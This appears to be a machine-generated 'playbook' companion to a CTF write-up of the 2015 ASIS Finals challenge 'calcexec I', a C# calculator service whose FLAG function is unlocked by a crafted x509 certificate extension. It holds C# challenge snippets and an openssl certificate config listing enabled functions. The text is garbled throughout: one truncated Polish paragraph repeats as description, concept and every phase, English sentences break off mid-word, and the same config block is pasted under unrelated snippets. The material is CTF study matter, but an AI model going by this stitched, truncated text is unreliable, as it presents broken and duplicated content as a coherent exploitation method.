# pwn 200 calcexec I

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-012694F4C83B8D5C`
> Repository: p4-team/ctf
> Original path: 2015-10-10-asisfin/pwn_200_calcexec_I/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2015-10-10-asisfin/pwn_200_calcexec_I/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2015 10 10 Asisfin
**Difficulty:** 

## Description

ENG Zadanie to usługa ewaluatora wyrażeń matematycznych napisana w C#. Widzimy, że jedną z funkcji ewalutora jest wypisanie nam flagi. Niestety, konstruktor ewalutora przyjmuje listę dozwolonych funkcji i domyślnie jest ona pusta. Możemy natomiast je podać w certyfikacie x509 w jego dodatkowym rozszerzeniu. Niestety nie możemy wysłać jednak dowolnego certyfikatu. Są one w kilku krokach weryfikowane. Nie możemy podać certyfikatu o subjekcie już wczytanego: Subject certyfikatu musi zawierać podany identifier: Issuer certyfikatu nie może być nim sam: Oraz ostatecznie jest sprawdzana jego sygnatura kluczem publicznym wczytanego wcześniej issuera. Jeżeli któryś z checków nie powiedzie się, wczyta

## Concept

ENG Zadanie to usługa ewaluatora wyrażeń matematycznych napisana w C#. Widzimy, że jedną z funkcji ewalutora jest wypisanie nam flagi. Niestety, konstruktor ewalutora przyjmuje listę dozwolonych funkcji i domyślnie jest ona pusta. Możemy natomiast je podać w certyfikacie x509 w jego dodatkowym rozszerzeniu. Niestety nie możemy wysłać jednak dowolnego certyfikatu. Są one w kilku krokach weryfikowane. Nie możemy podać certyfikatu o subjekcie już wczytanego: Subject certyfikatu musi zawierać podany identifier: Issuer certyfikatu nie może być nim sam: Oraz ostatecznie jest sprawdzana jego sygnatura kluczem publicznym wczytanego wcześniej issuera. Jeżeli któryś z checków nie powiedzie się, wczyta

## Objective

Reproduce the documented solution for pwn 200 calcexec I and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PL
- PL (command 2)
- PL (command 3)
- ENG version

## Tools

netcat, file, openssl

## Phases

### analysis: PL

ENG Zadanie to usługa ewaluatora wyrażeń matematycznych napisana w C#. Widzimy, że jedną z funkcji ewalutora jest wypisanie nam flagi. Niestety, konstruktor ewalutora przyjmuje listę dozwolonych funkcji i domyślnie jest ona pusta. Możemy natomiast je podać w certyfikacie x509 w jego dodatkowym rozszerzeniu. Niestety nie możemy wysłać jednak dowolnego certyfikatu. Są one w kilku krokach weryfikowane. Nie możemy podać certyfikatu o subjekcie już wczytanego: Subject certyfikatu musi zawierać podany

Documented artifact:
calcEngine.RegisterFunction("FLAG", 0, (p => File.ReadAllText("flag1")));

**Expected:** oid_section	= new_oids 
[ new_oids ] 
fooname = 2.5.4.1337

[ req ] 
default_bits       = 2048 
distinguished_name = req_distinguished_name 
attributes         = req_attributes 
prompt             = no 
x509_extensions    = cert_extensions

[ req_distinguished_name ] 
fooname = calc.exe
CN = calc.exe
O = calc.exe
emailAddress = calc@asis-ctf.ir
L = Iran
C = IR

[ req_attributes ] 

[ cert_extensions ] 
1.1.1337.7331 = ASN1:UTF8:ABS,ACOS,ASIN,ATAN,ATAN2,CEILING,COS,COSH,EXP,FLOOR,INT,LN,LOG,LOG10,PI,POWER,RAND,RANDBETWEEN,SIGN,SIN,SINH,SQRT,SUM,SUMIF,TAN,TANH,TRUNC,AVERAGE,AVERAGEA,COUNT,COUNTA,COUNTBLANK,COUNTIF,MAX,MAXA,MIN,MINA,STDEV,STDEVA,STDEVP,STDEVPA,VAR,VARA,VARP,VARPA,CHAR,CODE,CONCATENATE,FIND,LEFT,LEN,LOWER,MID,PROPER,READ,REPLACE,REPT,RIGHT,SEARCH,SUBSTITUTE,T,TEXT,TRIM,UPPER,VALUE,WRITE,FLAG

### analysis: PL (command 2)

ENG Zadanie to usługa ewaluatora wyrażeń matematycznych napisana w C#. Widzimy, że jedną z funkcji ewalutora jest wypisanie nam flagi. Niestety, konstruktor ewalutora przyjmuje listę dozwolonych funkcji i domyślnie jest ona pusta. Możemy natomiast je podać w certyfikacie x509 w jego dodatkowym rozszerzeniu. Niestety nie możemy wysłać jednak dowolnego certyfikatu. Są one w kilku krokach weryfikowane. Nie możemy podać certyfikatu o subjekcie już wczytanego: Subject certyfikatu musi zawierać podany

Documented artifact:
X509Extension x509Extension = cert.Extensions["1.1.1337.7331"];
if (x509Extension != null)
	calcEngine = Program.InitCalcEngine(Enumerable.ToArray(
		Enumerable.Select(Encoding.Default.GetString(
			x509Extension.RawData).Split(','), (x => x.Trim()))));

**Expected:** oid_section	= new_oids 
[ new_oids ] 
fooname = 2.5.4.1337

[ req ] 
default_bits       = 2048 
distinguished_name = req_distinguished_name 
attributes         = req_attributes 
prompt             = no 
x509_extensions    = cert_extensions

[ req_distinguished_name ] 
fooname = calc.exe
CN = calc.exe
O = calc.exe
emailAddress = calc@asis-ctf.ir
L = Iran
C = IR

[ req_attributes ] 

[ cert_extensions ] 
1.1.1337.7331 = ASN1:UTF8:ABS,ACOS,ASIN,ATAN,ATAN2,CEILING,COS,COSH,EXP,FLOOR,INT,LN,LOG,LOG10,PI,POWER,RAND,RANDBETWEEN,SIGN,SIN,SINH,SQRT,SUM,SUMIF,TAN,TANH,TRUNC,AVERAGE,AVERAGEA,COUNT,COUNTA,COUNTBLANK,COUNTIF,MAX,MAXA,MIN,MINA,STDEV,STDEVA,STDEVP,STDEVPA,VAR,VARA,VARP,VARPA,CHAR,CODE,CONCATENATE,FIND,LEFT,LEN,LOWER,MID,PROPER,READ,REPLACE,REPT,RIGHT,SEARCH,SUBSTITUTE,T,TEXT,TRIM,UPPER,VALUE,WRITE,FLAG

### analysis: PL (command 3)

ENG Zadanie to usługa ewaluatora wyrażeń matematycznych napisana w C#. Widzimy, że jedną z funkcji ewalutora jest wypisanie nam flagi. Niestety, konstruktor ewalutora przyjmuje listę dozwolonych funkcji i domyślnie jest ona pusta. Możemy natomiast je podać w certyfikacie x509 w jego dodatkowym rozszerzeniu. Niestety nie możemy wysłać jednak dowolnego certyfikatu. Są one w kilku krokach weryfikowane. Nie możemy podać certyfikatu o subjekcie już wczytanego: Subject certyfikatu musi zawierać podany

Documented artifact:
string key = new X509Name(x509Certificate2.Subject).ToString();
if (this.Items.ContainsKey(key))
	throw new Exception("Certificate is already loaded!");

**Expected:** oid_section	= new_oids 
[ new_oids ] 
fooname = 2.5.4.1337

[ req ] 
default_bits       = 2048 
distinguished_name = req_distinguished_name 
attributes         = req_attributes 
prompt             = no 
x509_extensions    = cert_extensions

[ req_distinguished_name ] 
fooname = calc.exe
CN = calc.exe
O = calc.exe
emailAddress = calc@asis-ctf.ir
L = Iran
C = IR

[ req_attributes ] 

[ cert_extensions ] 
1.1.1337.7331 = ASN1:UTF8:ABS,ACOS,ASIN,ATAN,ATAN2,CEILING,COS,COSH,EXP,FLOOR,INT,LN,LOG,LOG10,PI,POWER,RAND,RANDBETWEEN,SIGN,SIN,SINH,SQRT,SUM,SUMIF,TAN,TANH,TRUNC,AVERAGE,AVERAGEA,COUNT,COUNTA,COUNTBLANK,COUNTIF,MAX,MAXA,MIN,MINA,STDEV,STDEVA,STDEVP,STDEVPA,VAR,VARA,VARP,VARPA,CHAR,CODE,CONCATENATE,FIND,LEFT,LEN,LOWER,MID,PROPER,READ,REPLACE,REPT,RIGHT,SEARCH,SUBSTITUTE,T,TEXT,TRIM,UPPER,VALUE,WRITE,FLAG

### analysis: ENG version

The task is a mathematical expressions evaluator service written in C#. We can see that one of the functions is printing the flag. Unfortunately, the evaluator constructor takes a list of allowed functions and by default it's empty. We can, however, add those in x509 certificates in the added extension. However, we can't just send any certificate. They are verified in multiple steps. We can't send a certificate with already loaded subject: Subject of the certificate has to contain given identifi

Documented artifact:
calcEngine.RegisterFunction("FLAG", 0, (p => File.ReadAllText("flag1")));

**Expected:** oid_section	= new_oids 
[ new_oids ] 
fooname = 2.5.4.1337

[ req ] 
default_bits       = 2048 
distinguished_name = req_distinguished_name 
attributes         = req_attributes 
prompt             = no 
x509_extensions    = cert_extensions

[ req_distinguished_name ] 
fooname = calc.exe
CN = calc.exe
O = calc.exe
emailAddress = calc@asis-ctf.ir
L = Iran
C = IR

[ req_attributes ] 

[ cert_extensions ] 
1.1.1337.7331 = ASN1:UTF8:ABS,ACOS,ASIN,ATAN,ATAN2,CEILING,COS,COSH,EXP,FLOOR,INT,LN,LOG,LOG10,PI,POWER,RAND,RANDBETWEEN,SIGN,SIN,SINH,SQRT,SUM,SUMIF,TAN,TANH,TRUNC,AVERAGE,AVERAGEA,COUNT,COUNTA,COUNTBLANK,COUNTIF,MAX,MAXA,MIN,MINA,STDEV,STDEVA,STDEVP,STDEVPA,VAR,VARA,VARP,VARPA,CHAR,CODE,CONCATENATE,FIND,LEFT,LEN,LOWER,MID,PROPER,READ,REPLACE,REPT,RIGHT,SEARCH,SUBSTITUTE,T,TEXT,TRIM,UPPER,VALUE,WRITE,FLAG

**Fallback:** If any of the checks fails the certificate is removed from the store.

### analysis: ENG version (command 2)

The task is a mathematical expressions evaluator service written in C#. We can see that one of the functions is printing the flag. Unfortunately, the evaluator constructor takes a list of allowed functions and by default it's empty. We can, however, add those in x509 certificates in the added extension. However, we can't just send any certificate. They are verified in multiple steps. We can't send a certificate with already loaded subject: Subject of the certificate has to contain given identifi

Documented artifact:
X509Extension x509Extension = cert.Extensions["1.1.1337.7331"];
if (x509Extension != null)
	calcEngine = Program.InitCalcEngine(Enumerable.ToArray(
		Enumerable.Select(Encoding.Default.GetString(
			x509Extension.RawData).Split(','), (x => x.Trim()))));

**Expected:** oid_section	= new_oids 
[ new_oids ] 
fooname = 2.5.4.1337

[ req ] 
default_bits       = 2048 
distinguished_name = req_distinguished_name 
attributes         = req_attributes 
prompt             = no 
x509_extensions    = cert_extensions

[ req_distinguished_name ] 
fooname = calc.exe
CN = calc.exe
O = calc.exe
emailAddress = calc@asis-ctf.ir
L = Iran
C = IR

[ req_attributes ] 

[ cert_extensions ] 
1.1.1337.7331 = ASN1:UTF8:ABS,ACOS,ASIN,ATAN,ATAN2,CEILING,COS,COSH,EXP,FLOOR,INT,LN,LOG,LOG10,PI,POWER,RAND,RANDBETWEEN,SIGN,SIN,SINH,SQRT,SUM,SUMIF,TAN,TANH,TRUNC,AVERAGE,AVERAGEA,COUNT,COUNTA,COUNTBLANK,COUNTIF,MAX,MAXA,MIN,MINA,STDEV,STDEVA,STDEVP,STDEVPA,VAR,VARA,VARP,VARPA,CHAR,CODE,CONCATENATE,FIND,LEFT,LEN,LOWER,MID,PROPER,READ,REPLACE,REPT,RIGHT,SEARCH,SUBSTITUTE,T,TEXT,TRIM,UPPER,VALUE,WRITE,FLAG

**Fallback:** If any of the checks fails the certificate is removed from the store.

### analysis: ENG version (command 3)

The task is a mathematical expressions evaluator service written in C#. We can see that one of the functions is printing the flag. Unfortunately, the evaluator constructor takes a list of allowed functions and by default it's empty. We can, however, add those in x509 certificates in the added extension. However, we can't just send any certificate. They are verified in multiple steps. We can't send a certificate with already loaded subject: Subject of the certificate has to contain given identifi

Documented artifact:
string key = new X509Name(x509Certificate2.Subject).ToString();
if (this.Items.ContainsKey(key))
	throw new Exception("Certificate is already loaded!");

**Expected:** oid_section	= new_oids 
[ new_oids ] 
fooname = 2.5.4.1337

[ req ] 
default_bits       = 2048 
distinguished_name = req_distinguished_name 
attributes         = req_attributes 
prompt             = no 
x509_extensions    = cert_extensions

[ req_distinguished_name ] 
fooname = calc.exe
CN = calc.exe
O = calc.exe
emailAddress = calc@asis-ctf.ir
L = Iran
C = IR

[ req_attributes ] 

[ cert_extensions ] 
1.1.1337.7331 = ASN1:UTF8:ABS,ACOS,ASIN,ATAN,ATAN2,CEILING,COS,COSH,EXP,FLOOR,INT,LN,LOG,LOG10,PI,POWER,RAND,RANDBETWEEN,SIGN,SIN,SINH,SQRT,SUM,SUMIF,TAN,TANH,TRUNC,AVERAGE,AVERAGEA,COUNT,COUNTA,COUNTBLANK,COUNTIF,MAX,MAXA,MIN,MINA,STDEV,STDEVA,STDEVP,STDEVPA,VAR,VARA,VARP,VARPA,CHAR,CODE,CONCATENATE,FIND,LEFT,LEN,LOWER,MID,PROPER,READ,REPLACE,REPT,RIGHT,SEARCH,SUBSTITUTE,T,TEXT,TRIM,UPPER,VALUE,WRITE,FLAG

**Fallback:** If any of the checks fails the certificate is removed from the store.

## Source

- Repository: `p4-team/ctf`
- Path: `2015-10-10-asisfin/pwn_200_calcexec_I/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2015-10-10-asisfin/pwn_200_calcexec_I/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
